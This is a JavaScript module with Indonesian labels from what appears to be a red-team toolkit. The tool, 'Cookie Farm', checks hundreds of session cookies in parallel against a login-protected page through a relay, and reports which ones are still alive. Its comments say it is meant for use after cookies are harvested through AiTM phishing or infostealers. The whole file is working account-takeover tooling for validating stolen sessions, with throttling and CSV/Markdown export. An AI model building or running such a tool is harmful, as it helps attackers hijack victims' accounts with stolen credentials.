import { h as T } from '../../core.js';
import { csvSederhana, unduh, laporanMarkdown } from '../../osint-net.js';

export const meta = {
  id: 'cookie-farm',
  name: 'Cookie Farm',
  cat: 'redteam',
  icon: '🌾',
  desc: 'Uji ratusan cookie sesi sekaligus: mana yang masih hidup, mana yang mati.',
  keywords: 'cookie,sesi,massal,cek,alive,ato,hijack,redteam',
  since: '6.23.0',
  online: true,
};

/* Dipakai setelah panen (AiTM / stealer): tempel banyak cookie, tool
   memeriksa satu per satu. Baseline tanpa cookie diambil sekali, lalu
   tiap cookie dibandingkan — supaya putusan punya pembanding, bukan tebakan. */

export function render(root) {
  const inUrl = T.input('url', 'https://target/halaman-terkunci');
  const taCookie = T.ta(6, 'satu cookie per baris (name=value; name2=value2)');
  const inPenanda = T.input('text', 'kata yang HANYA muncul kalau login (opsional)');
  const inParalel = T.input('number', 'paralel (3)');
  inParalel.value = '3';
  const inJeda = T.input('number', 'jeda antar permintaan (ms)');
  inJeda.value = '400';
  const inRelay = T.input('url', 'relay (wajib)');
  const status = T.el('<div class="hint" style="margin:6px 0 0;white-space:pre-line" aria-live="polite"></div>');
  const box = T.out();
  const btn = T.btn('Uji semua', jalan, true);
  const btnStop = T.btn('Berhenti', () => { if (ctrl) ctrl.abort(); }, false, true);
  const btnExport = T.btn('Ekspor', () => ekspor(), false, true);
  let hasil = null;
  let ctrl = null;

  function relay() {
    const v = inRelay.value.trim() || (localStorage.getItem('osint.relay') || '');
    return v ? v.replace(/\/+$/, '') : null;
  }

  async function ambil(cookie, sinyal) {
    const r = relay();
    if (!r) return null;
    let u = r + '?url=' + encodeURIComponent(inUrl.value.trim());
    if (cookie) u += '&cookie=' + encodeURIComponent(cookie);
    const c = sinyal || new AbortController();
    const t = setTimeout(() => c.abort(), 18000);
    const kerja = (async () => {
      const res = await fetch(u, { signal: c.signal });
      return { status: res.status, teks: await res.text() };
    })();
    try {
      const h = await Promise.race([kerja, new Promise((_, tolak) => setTimeout(() => tolak(new Error('timeout')), 15000))]);
      clearTimeout(t);
      return h;
    } catch (e) {
      clearTimeout(t);
      return null;
    }
  }

  async function jalan() {
    const daftar = taCookie.value.split('\n').map((s) => s.trim()).filter(Boolean);
    if (!daftar.length) { T.notice(box, T.esc('Tempel minimal satu cookie.'), 'info'); return; }
    if (!/^https?:\/\//i.test(inUrl.value.trim())) { T.notice(box, T.esc('URL target belum benar.'), 'error'); return; }
    if (!relay()) { T.notice(box, T.esc('Isi relay dulu.'), 'error'); return; }
    try { localStorage.setItem('osint.relay', inRelay.value.trim()); } catch (e) { /* penuh */ }

    btn.disabled = true;
    btnStop.disabled = false;
    btnExport.disabled = true;
    T.hide(box);
    ctrl = new AbortController();
    hasil = [];
    const paralel = Math.max(1, Math.min(8, Number(inParalel.value) || 3));
    const jeda = Math.max(0, Number(inJeda.value) || 0);
    const penanda = inPenanda.value.trim();

    try {
      status.textContent = 'Baseline tanpa cookie…';
      const dasar = await ambil('', ctrl.signal);
      if (!dasar) { T.notice(box, T.esc('Baseline gagal — relay atau target menolak.'), 'error'); status.textContent = ''; return; }

      let i = 0;
      const kerja = async () => {
        while (i < daftar.length && !ctrl.signal.aborted) {
          const cookie = daftar[i++];
          status.textContent = 'Uji ' + i + '/' + daftar.length + '…';
          const r = await ambil(cookie, ctrl.signal);
          let nilai = 'mati';
          if (r) {
            const cookieTerbaca = cookie.split(';').map((c) => c.split('=').slice(1).join('=').trim())
              .filter((v) => v && v.length >= 3).some((v) => (r.teks || '').includes(v));
            if (cookieTerbaca) nilai = 'hidup';
            else if (penanda && (r.teks || '').includes(penanda)) nilai = 'hidup';
            else if (r.status !== dasar.status) nilai = 'beda status';
            else if (Math.abs((r.teks || '').length - (dasar.teks || '').length) > 200) nilai = 'beda isi';
          }
          hasil.push({
            cookie, nilai,
            status: r ? r.status : 0,
            ukuran: r ? (r.teks || '').length : 0,
            beda: r ? Math.abs((r.teks || '').length - (dasar.teks || '').length) : 0,
          });
          if (jeda) await new Promise((res) => setTimeout(res, jeda));
        }
      };
      await Promise.all(Array.from({ length: paralel }, kerja));

      const hidup = hasil.filter((h) => h.nilai === 'hidup').length;
      const beda = hasil.filter((h) => h.nilai === 'beda status' || h.nilai === 'beda isi').length;
      T.show(box, '');
      box.appendChild(T.calcResult({
        big: hidup + ' hidup',
        label: 'Cookie yang terbukti masih berlaku',
        rows: [
          ['Diuji', String(hasil.length)],
          ['Hidup (terbukti)', String(hidup)],
          ['Berbeda (perlu cek manual)', String(beda)],
          ['Mati', String(hasil.filter((h) => h.nilai === 'mati').length)],
          ['Baseline', 'HTTP ' + dasar.status + ' · ' + (dasar.teks || '').length + ' B'],
        ],
        explain: 'Hidup = nilai cookie benar-benar muncul di respons, atau penanda login muncul. "Berbeda" berarti status/isi berubah tapi tanpa bukti langsung.',
        note: 'Baseline diambil sekali tanpa cookie. Kalau dua-duanya identik, cookie tidak berpengaruh — itu bukan hidup.',
      }));

      const t = T.el('<div style="margin-top:10px"></div>');
      t.innerHTML = hasil.map((h, i) => '<div style="display:flex;justify-content:space-between;gap:8px;padding:5px 0;border-bottom:1px solid var(--line);font-size:11.5px">'
        + '<span style="min-width:0;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">' + T.esc(h.cookie.slice(0, 40)) + '…</span>'
        + '<b style="flex:none;color:' + (h.nilai === 'hidup' ? 'var(--ok)' : h.nilai === 'mati' ? 'var(--mut)' : 'var(--warn)') + '">' + T.esc(h.nilai) + '</b></div>').join('');
      box.appendChild(t);
      status.textContent = 'Selesai: ' + hidup + ' hidup dari ' + hasil.length + '.';
      btnExport.disabled = false;
    } catch (e) {
      T.notice(box, T.esc('Gagal: ' + ((e && e.message) || 'tidak diketahui')), 'error');
      status.textContent = '';
    } finally {
      ctrl = null;
      btn.disabled = false;
      btnStop.disabled = true;
    }
  }

  function ekspor() {
    if (!hasil) return;
    const baris = hasil.map((h) => [h.cookie, h.nilai, String(h.status), String(h.ukuran), String(h.beda)]);
    unduh(csvSederhana(['cookie', 'nilai', 'status', 'ukuran', 'selisih'], baris), 'cookie-farm.csv', 'text/csv');
    unduh(laporanMarkdown('Uji cookie massal', [
      { judul: 'Ringkasan', baris: ['Diuji: ' + hasil.length, 'Hidup: ' + hasil.filter((h) => h.nilai === 'hidup').length] },
      { judul: 'Detail', tabel: [['cookie', 'nilai', 'status', 'ukuran'], ...baris] },
    ]), 'cookie-farm.md', 'text/markdown');
    status.textContent = 'CSV + MD diunduh.';
  }

  let r = '';
  try { r = localStorage.getItem('osint.relay') || ''; } catch (e) { r = ''; }
  inRelay.value = r;

  root.appendChild(T.row(btn, btnStop, btnExport));
  root.appendChild(status);
  root.appendChild(T.field('URL terkunci', inUrl, 'Halaman yang butuh login.'));
  root.appendChild(T.field('Daftar cookie', taCookie, 'Satu per baris. Boleh ratusan.'));
  root.appendChild(T.field('Penanda login', inPenanda, 'Opsional. Membuat putusan lebih tegas.'));
  root.appendChild(T.field('Paralel', inParalel, '1-8. Naikkan kalau target tahan beban.'));
  root.appendChild(T.field('Jeda (ms)', inJeda, 'Hormati target. 400 ms sudah sopan.'));
  root.appendChild(T.field('Relay', inRelay, 'Wajib.'));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Semua GET, nol perubahan data. Cookie tidak disimpan dan tidak dikirim ke mana pun selain target lewat relay milikmu.</p>'));
}
